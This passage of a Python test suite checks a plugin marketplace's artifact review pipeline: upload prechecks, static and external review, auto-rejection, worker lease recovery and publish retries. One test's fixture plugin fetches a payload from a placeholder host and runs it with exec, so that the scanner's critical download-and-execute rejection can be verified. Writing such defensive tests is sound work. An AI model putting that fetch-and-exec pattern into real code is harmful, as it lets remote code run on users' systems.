    assert artifact["policy_version_id"] != active_policy["id"]


def test_external_deterministic_critical_finding_auto_rejects_in_routing(tmp_path: Path) -> None:
    async def scenario() -> tuple[
        dict[str, Any],
        list[dict[str, Any]],
        list[dict[str, Any]],
        list[dict[str, Any]],
    ]:
        market_pem, peer_pub_pem, _, peer_priv = _pem_pair()
        settings = _external_settings(
            tmp_path / "critical",
            market_pem=market_pem,
            peer_pub_pem=peer_pub_pem,
        )
        store = InMemoryMarketStore()
        owner = store.upsert_github_user({"id": "100", "login": "alice", "name": "Alice"})
        plugin = store.register_plugin(
            owner,
            {
                "name": "astrbot_plugin_demo",
                "display_name": "Demo",
                "desc": "Demo plugin",
                "author": "Alice",
                "repo": "https://github.com/alice/astrbot_plugin_demo",
                "tags": [],
                "category": "other",
            },
        )
        repository = InMemoryArtifactRepository(store)
        await _activate_compatible_policy(repository, version="critical-static-policy")
        storage = LocalArtifactStorage(
            settings.artifacts.local_root,
            settings.artifacts.cdn_base_url,
        )
        service = ArtifactService(
            repository=repository,
            storage=storage,
            github=GithubSourceClient(),
            max_upload_bytes=settings.artifacts.max_upload_bytes,
        )

        def critical_finding(row: Mapping[str, Any]) -> list[dict[str, Any]]:
            main_file = next(
                item for item in repository.files[row["artifact_id"]] if item["path"] == "main.py"
            )
            return [
                {
                    "check_id": "static_ast_graph",
                    "rule_id": "PY006",
                    "severity": "critical",
                    "category": "download_and_execute",
                    "path": "main.py",
                    "line_start": 2,
                    "line_end": 3,
                    "file_sha256": main_file["sha256"],
                    "message": "Downloads payload and executes it",
                    "evidence_excerpt": (
                        '{"source":"response_body","source_line":2,"sink":"execution","sink_line":3}'
                    ),
                    "deterministic": True,
                }
            ]

        transport = _make_external_transport(
            repository=repository,
            peer_priv=peer_priv,
            findings_factory=critical_finding,
        )
        client = ExternalReviewClient(settings.artifacts.external_review, transport=transport)
        runner = ArtifactJobRunner(
            repository=repository,
            storage=storage,
            prechecker=ArchivePrechecker(settings.artifacts),
            worker_id="critical-static-worker",
            lease_seconds=60,
            poll_seconds=1,
            advanced_review_enabled=True,
            external_review_settings=settings.artifacts.external_review,
            external_review_client=client,
            redis_client=_MemoryRedis(),
        )
        try:
            submitted = await service.submit_upload(
                precheck_config=settings.artifacts,
                plugin=plugin,
                user=owner,
                stream=byte_stream(
                    plugin_zip(
                        main_source=(
                            "import requests\n"
                            "payload = requests.get('https://example.invalid/payload').text\n"
                            "exec(payload)\n"
                        )
                    )
                ),
            )
            assert await runner.run_once() == 1
            assert await runner.run_once() == 1
            assert await runner.run_once() == 1
            req = next(iter(repository.external_review_requests.values()))
            req["next_reconcile_at"] = datetime.now(UTC) - timedelta(seconds=1)
            assert await runner.run_once() == 1
            assert await runner.run_once() == 1
            artifact = await repository.get_artifact(submitted["id"])
            assert artifact is not None
            return (
                artifact,
                await repository.list_artifact_jobs(submitted["id"]),
                await repository.list_review_runs(submitted["id"]),
                await repository.list_review_decisions(submitted["id"]),
            )
        finally:
            await runner.close()
            await service.close()

    artifact, jobs, runs, decisions = asyncio.run(scenario())

    static_run = next(run for run in runs if run["type"] == "static")
    routing_run = next(run for run in runs if run["type"] == "routing")
    assert artifact["review_status"] == "rejected"
    assert artifact["rejection_code"] == "deterministic_finding_reject"
    assert static_run["status"] == "succeeded"
    assert routing_run["status"] == "succeeded"
    assert any(job["type"] == "route_review" and job["status"] == "succeeded" for job in jobs)
    assert decisions[-1]["action"] == "auto_reject"


def test_terminal_precheck_failure_closes_run_and_marks_processing_failed(tmp_path: Path) -> None:
    async def scenario() -> tuple[dict[str, Any], list[dict[str, Any]], list[dict[str, Any]]]:
        settings = load_settings(
            {
                "ARTIFACTS_ENABLED": "true",
                "ARTIFACT_LOCAL_ROOT": str(tmp_path / "storage"),
                "ARTIFACT_CDN_BASE_URL": "https://cdn.example.test",
                "DATABASE_URL": "postgresql://example.invalid/market",
            }
        )
        store = InMemoryMarketStore()
        owner = store.upsert_github_user({"id": "100", "login": "alice", "name": "Alice"})
        plugin = store.register_plugin(
            owner,
            {
                "name": "astrbot_plugin_demo",
                "display_name": "Demo",
                "desc": "Demo plugin",
                "author": "Alice",
                "repo": "https://github.com/alice/astrbot_plugin_demo",
                "tags": [],
            },
        )
        repository = InMemoryArtifactRepository(store)
        await _activate_compatible_policy(repository)
        storage = LocalArtifactStorage(
            settings.artifacts.local_root, settings.artifacts.cdn_base_url
        )
        service = ArtifactService(
            repository=repository,
            storage=storage,
            github=GithubSourceClient(),
            max_upload_bytes=settings.artifacts.max_upload_bytes,
        )
        runner = ArtifactJobRunner(
            repository=repository,
            storage=storage,
            prechecker=ArchivePrechecker(settings.artifacts),
            worker_id="failure-worker",
            lease_seconds=60,
            poll_seconds=1,
        )
        try:
            submitted = await service.submit_upload(
                precheck_config=settings.artifacts,
                plugin=plugin,
                user=owner,
                stream=byte_stream(plugin_zip()),
            )
            artifact = await repository.get_artifact(submitted["id"])
            assert artifact
            target = storage.quarantine_root / str(artifact["quarantine_key"])
            target.write_bytes(b"tampered")
            await runner.run_once()
            finished_artifact = await repository.get_artifact(submitted["id"])
            assert finished_artifact is not None
            return (
                finished_artifact,
                await repository.list_review_runs(submitted["id"]),
                list(repository.jobs.values()),
            )
        finally:
            await service.close()

    artifact, runs, jobs = asyncio.run(scenario())

    assert artifact["review_status"] == "processing_failed"
    assert runs[-1]["status"] == "failed"
    assert jobs[0]["status"] == "failed"


def test_precheck_and_diff_redelivery_preserve_existing_terminal_decisions(tmp_path: Path) -> None:
    async def scenario() -> None:
        repository, owner, plugin = make_repository()
        policy = await _activate_compatible_policy(repository)
        artifact = await repository.create_artifact(
            {**artifact_payload(plugin, owner), "policy_version_id": policy["id"]}
        )
        aid = artifact["id"]
        await repository.transition_review_status(aid, "prechecking")
        await repository.transition_review_status(aid, "scanning")
        old_run = await repository.create_review_run(
            {
                "artifact_id": aid,
                "type": "diff",
                "status": "succeeded",
                "tool_name": "artifact-diff",
                "tool_version": DIFF_TOOL_VERSION,
                "policy_version_id": policy["id"],
            }
        )
        rejected = await repository.decide_artifact(
            aid,
            action="auto_reject",
            target_status="rejected",
            reviewer=None,
            reason="已由外部审查拒绝",
            rejection_code="deterministic_finding_reject",
            risk_level="critical",
            idempotency_key="old-diff-decision",
            policy_version_id=policy["id"],
        )
        assert rejected is not None
        decisions = await repository.list_review_decisions(aid)
        runner = ArtifactJobRunner(
            repository=repository,
            storage=LocalArtifactStorage(tmp_path, "https://cdn.example.test"),
            prechecker=ArchivePrechecker(load_settings({}).artifacts),
            worker_id="redelivery-worker",
            lease_seconds=60,
            poll_seconds=1,
        )
        await runner._run_review_stage(
            {"id": "job-redelivery", "type": JobType.DIFF_GRAPH.value, "artifact_id": aid}
        )
        assert await repository.list_review_runs(aid) == [old_run]
        assert await repository.list_review_decisions(aid) == decisions
        current = await repository.get_artifact(aid)
        assert current and current["review_status"] == "rejected"

    asyncio.run(scenario())


def test_precheck_and_diff_recover_lost_worker_leases(tmp_path: Path) -> None:
    async def scenario() -> tuple[dict[str, Any], list[dict[str, Any]], list[dict[str, Any]]]:
        market_pem, peer_pub_pem, _, peer_priv = _pem_pair()
        settings = _external_settings(
            tmp_path / "lease",
            market_pem=market_pem,
            peer_pub_pem=peer_pub_pem,
        )
        store = InMemoryMarketStore()
        owner = store.upsert_github_user({"id": "100", "login": "alice", "name": "Alice"})
        plugin = store.register_plugin(
            owner,
            {
                "name": "astrbot_plugin_demo",
                "display_name": "Demo",
                "desc": "Demo plugin",
                "author": "Alice",
                "repo": "https://github.com/alice/astrbot_plugin_demo",
                "tags": [],
            },
        )
        repository = InMemoryArtifactRepository(store)
        await _activate_compatible_policy(repository)
        storage = LocalArtifactStorage(
            settings.artifacts.local_root,
            settings.artifacts.cdn_base_url,
        )
        service = ArtifactService(
            repository=repository,
            storage=storage,
            github=GithubSourceClient(),
            max_upload_bytes=settings.artifacts.max_upload_bytes,
        )
        transport = _make_external_transport(repository=repository, peer_priv=peer_priv)
        client = ExternalReviewClient(settings.artifacts.external_review, transport=transport)
        runner = ArtifactJobRunner(
            repository=repository,
            storage=storage,
            prechecker=ArchivePrechecker(settings.artifacts),
            worker_id="lease-recovery-worker",
            lease_seconds=60,
            poll_seconds=1,
            advanced_review_enabled=True,
            external_review_settings=settings.artifacts.external_review,
            external_review_client=client,
            redis_client=_MemoryRedis(),
        )
        try:
            submitted = await service.submit_upload(
                precheck_config=settings.artifacts,
                plugin=plugin,
                user=owner,
                stream=byte_stream(plugin_zip(main_source=VERSION_LOOKUP_SOURCE)),
            )
            precheck_job = (await repository.claim_jobs("crashed-precheck-worker", 1, 60))[0]
            await repository.transition_review_status(submitted["id"], "prechecking")
            repository.jobs[precheck_job["id"]]["lease_expires_at"] = "2000-01-01T00:00:00+00:00"
            assert await runner.run_once() == 1

            diff_job = (await repository.claim_jobs("lost-diff-ack-worker", 1, 60))[0]
            assert diff_job["type"] == "diff_graph"
            await runner._run_review_stage(diff_job)
            repository.jobs[diff_job["id"]]["lease_expires_at"] = "2000-01-01T00:00:00+00:00"
            assert await runner.run_once() == 1
            assert await runner.run_once() == 1
            req = next(iter(repository.external_review_requests.values()))
            req["next_reconcile_at"] = datetime.now(UTC) - timedelta(seconds=1)
            assert await runner.run_once() == 1
            assert await runner.run_once() == 1
            artifact = await repository.get_artifact(submitted["id"])
            assert artifact is not None
            return (
                artifact,
                await repository.list_review_runs(submitted["id"]),
                await repository.list_artifact_jobs(submitted["id"]),
            )
        finally:
            await runner.close()
            await service.close()

    artifact, runs, jobs = asyncio.run(scenario())

    precheck_runs = [run for run in runs if run["type"] == "precheck"]
    diff_runs = [run for run in runs if run["type"] == "diff"]
    precheck_job = next(job for job in jobs if job["type"] == "precheck")
    diff_job = next(job for job in jobs if job["type"] == "diff_graph")
    assert artifact["review_status"] == "pending_review"
    assert [(run["attempt"], run["status"]) for run in precheck_runs] == [(2, "succeeded")]
    assert [(run["attempt"], run["status"]) for run in diff_runs] == [(1, "succeeded")]
    assert not any(job["type"] == "publish" for job in jobs)
    assert precheck_job["attempts"] == 2 and precheck_job["status"] == "succeeded"
    assert diff_job["attempts"] == 2 and diff_job["status"] == "succeeded"


def test_object_success_database_failure_never_exposes_release(tmp_path: Path) -> None:
    async def scenario() -> tuple[dict[str, Any], dict[str, Any], int, int]:
        market_pem, peer_pub_pem, _, peer_priv = _pem_pair()
        settings = _external_settings(
            tmp_path / "db-failure",
            market_pem=market_pem,
            peer_pub_pem=peer_pub_pem,
        )
        store = InMemoryMarketStore()
        owner = store.upsert_github_user({"id": "100", "login": "alice", "name": "Alice"})
        plugin = store.register_plugin(
            owner,
            {
                "name": "astrbot_plugin_demo",
                "display_name": "Demo",
                "desc": "Demo plugin",
                "author": "Alice",
                "repo": "https://github.com/alice/astrbot_plugin_demo",
                "tags": [],
            },
        )
        updated_plugin = store.update_plugin_metadata(plugin["id"], {"repo_version": "v1.0.0"})
        assert updated_plugin is not None
        plugin = updated_plugin
        repository = InMemoryArtifactRepository(store)
        await _activate_compatible_policy(repository)
        storage = LocalArtifactStorage(
            settings.artifacts.local_root, settings.artifacts.cdn_base_url
        )
        service = ArtifactService(
            repository=repository,
            storage=storage,
            github=GithubSourceClient(),
            max_upload_bytes=settings.artifacts.max_upload_bytes,
        )
        transport = _make_external_transport(repository=repository, peer_priv=peer_priv)
        client = ExternalReviewClient(settings.artifacts.external_review, transport=transport)
        runner = ArtifactJobRunner(
            repository=repository,
            storage=storage,
            prechecker=ArchivePrechecker(settings.artifacts),
            worker_id="publish-failure-worker",
            lease_seconds=60,
            poll_seconds=1,
            advanced_review_enabled=True,
            external_review_settings=settings.artifacts.external_review,
            external_review_client=client,
            redis_client=_MemoryRedis(),
        )
        try:
            submitted = await service.submit_upload(
                precheck_config=settings.artifacts,
                plugin=plugin,
                user=owner,
                stream=byte_stream(plugin_zip()),
            )
            for _ in range(3):
                await runner.run_once()
            req = next(iter(repository.external_review_requests.values()))
            req["next_reconcile_at"] = datetime.now(UTC) - timedelta(seconds=1)
            await runner.run_once()
            await runner.run_once()
            await service.approve(
                artifact_id=submitted["id"],
                reviewer={"id": "admin", "internal_username": "admin"},
                reason="passed",
                idempotency_key="approve-before-db-failure",
            )

            async def fail_publish(*args: object, **kwargs: object) -> dict[str, Any]:
                raise RuntimeError("database commit unavailable")

            with patch.object(repository, "publish_artifact", new=fail_publish):
                await runner.run_once()
            before_cleanup = len(list(storage.published_root.rglob("*.zip")))
            await runner.run_once()
            after_cleanup = len(list(storage.published_root.rglob("*.zip")))
            finished_artifact = await repository.get_artifact(submitted["id"])
            finished_plugin = store.get_plugin(plugin["id"])
            assert finished_artifact is not None
            assert finished_plugin is not None
            return (
                finished_artifact,
                finished_plugin,
                before_cleanup,
                after_cleanup,
            )
        finally:
            await runner.close()
            await service.close()

    artifact, plugin, before_cleanup, after_cleanup = asyncio.run(scenario())

    assert artifact["publication_status"] == "publish_failed"
    assert plugin.get("current_artifact_id") in {None, ""}
    assert before_cleanup == 1
    assert after_cleanup == 0


def test_publish_retries_transient_storage_error_and_fails_immediately_on_permanent_error(
    tmp_path: Path,
) -> None:
    async def run_case(
        failure: ArtifactStorageError,
    ) -> tuple[dict[str, Any], dict[str, Any], list[dict[str, Any]]]:
        market_pem, peer_pub_pem, _, peer_priv = _pem_pair()
        settings = _external_settings(
            tmp_path / failure.code,
            market_pem=market_pem,
            peer_pub_pem=peer_pub_pem,
        )
        store = InMemoryMarketStore()
        owner = store.upsert_github_user({"id": "100", "login": "alice", "name": "Alice"})
        plugin = store.register_plugin(
            owner,
            {
                "name": "astrbot_plugin_demo",
                "display_name": "Demo",
                "desc": "Demo plugin",
                "author": "Alice",
                "repo": "https://github.com/alice/astrbot_plugin_demo",
                "tags": [],
            },
        )
        updated_plugin = store.update_plugin_metadata(plugin["id"], {"repo_version": "v1.0.0"})
        assert updated_plugin is not None
        plugin = updated_plugin
        repository = InMemoryArtifactRepository(store)
        await _activate_compatible_policy(repository)
        storage = LocalArtifactStorage(
            settings.artifacts.local_root, settings.artifacts.cdn_base_url
        )
        service = ArtifactService(
            repository=repository,
            storage=storage,
            github=GithubSourceClient(),
            max_upload_bytes=settings.artifacts.max_upload_bytes,
        )
        transport = _make_external_transport(repository=repository, peer_priv=peer_priv)
        client = ExternalReviewClient(settings.artifacts.external_review, transport=transport)
        runner = ArtifactJobRunner(
            repository=repository,
            storage=storage,
            prechecker=ArchivePrechecker(settings.artifacts),
            worker_id=f"publish-retry-{failure.code}",
            lease_seconds=60,
            poll_seconds=1,
            advanced_review_enabled=True,
            external_review_settings=settings.artifacts.external_review,
            external_review_client=client,
            redis_client=_MemoryRedis(),
        )
        try:
            submitted = await service.submit_upload(
                precheck_config=settings.artifacts,
                plugin=plugin,
                user=owner,
                stream=byte_stream(plugin_zip()),
            )
            for _ in range(3):
                await runner.run_once()
            req = next(iter(repository.external_review_requests.values()))
            req["next_reconcile_at"] = datetime.now(UTC) - timedelta(seconds=1)
            await runner.run_once()
            await runner.run_once()
            await service.approve(
                artifact_id=submitted["id"],
                reviewer={"id": "admin", "internal_username": "admin"},
                reason="passed",
                idempotency_key=f"approve-{failure.code}",
            )

            real_publish = storage.publish_if_absent
            calls = 0

            async def flaky_publish(
                source_key: str,
                published_key: str,
                expected_sha256: str,
                *,
                expected_size_bytes: int | None = None,
            ):
                nonlocal calls
                calls += 1
                if calls == 1:
                    raise failure
                return await real_publish(
                    source_key,
                    published_key,
                    expected_sha256,
                    expected_size_bytes=expected_size_bytes,
                )

            with patch.object(storage, "publish_if_absent", new=flaky_publish):
                await runner.run_once()

            publish_job = next(
                job
                for job in repository.jobs.values()
                if job["artifact_id"] == submitted["id"] and job["type"] == "publish"
            )
            if failure.retryable:
                assert publish_job["status"] == "queued"
                assert publish_job["attempts"] == 1
                assert publish_job["last_error_code"] == failure.code
                assert not any(
                    ev["event_type"] == "artifact_publish_failed"
                    for ev in repository.outbox.values()
                )
                publish_job["available_at"] = (datetime.now(UTC) - timedelta(seconds=1)).isoformat()
                # Run cleanup_orphan and the retried publish attempt.
                with patch.object(storage, "publish_if_absent", new=flaky_publish):
                    await runner.run_once()
                    await runner.run_once()
            finished_artifact = await repository.get_artifact(submitted["id"])
            assert finished_artifact is not None
            return (
                finished_artifact,
                dict(publish_job),
                list(repository.outbox.values()),
            )
        finally:
            await runner.close()
            await service.close()

    transient_artifact, transient_job, transient_outbox = asyncio.run(
        run_case(
            ArtifactStorageError(
                "imgbed_network_error",
                "ImgBed POST request failed: ReadTimeout",
                retryable=True,
            )
        )
    )
    assert transient_artifact["publication_status"] == "published"
    assert transient_job["status"] == "succeeded"
    assert transient_job["attempts"] == 2
    assert any(ev["event_type"] == "artifact_published" for ev in transient_outbox)
    assert not any(ev["event_type"] == "artifact_publish_failed" for ev in transient_outbox)

    perm_artifact, perm_job, perm_outbox = asyncio.run(
        run_case(
            ArtifactStorageError(
                "imgbed_auth_failed",
                "ImgBed rejected token (401)",
                retryable=False,
            )
        )
    )
    assert perm_artifact["publication_status"] == "publish_failed"
    assert perm_job["status"] == "failed"
    assert perm_job["attempts"] == 1
    assert any(ev["event_type"] == "artifact_publish_failed" for ev in perm_outbox)
